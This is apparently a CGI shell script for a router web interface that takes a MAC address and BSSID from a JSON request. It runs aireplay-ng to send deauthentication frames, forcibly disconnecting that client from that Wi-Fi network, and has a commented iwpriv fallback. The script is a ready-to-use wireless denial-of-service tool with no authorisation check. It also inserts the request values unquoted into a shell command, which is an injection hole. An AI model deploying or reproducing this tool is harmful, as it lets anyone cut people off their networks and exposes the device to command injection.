#!/bin/sh
echo "Content-Type: application/json"
echo ""

read -n "$CONTENT_LENGTH" QUERY_STRING
MAC=$(echo "$QUERY_STRING" | sed -n 's/.*"mac":"\([^"]*\)".*/\1/p')
BSSID=$(echo "$QUERY_STRING" | sed -n 's/.*"bssid":"\([^"]*\)".*/\1/p')

if [ -z "$MAC" ] || [ -z "$BSSID" ]; then
    echo "{\"error\": \"Missing MAC or BSSID\"}"
    exit
fi

# Attempt deauth using aireplay-ng
aireplay-ng --deauth 10 -a $BSSID -c $MAC ra0 > /dev/null 2>&1
# Fallback to manual disassoc frames if needed (using mtk binary if exists)
# iwpriv ra0 set DisConnectMac=$MAC 2>/dev/null

echo "{\"ok\": true, \"msg\": \"Sent deauth to $MAC on $BSSID\"}"
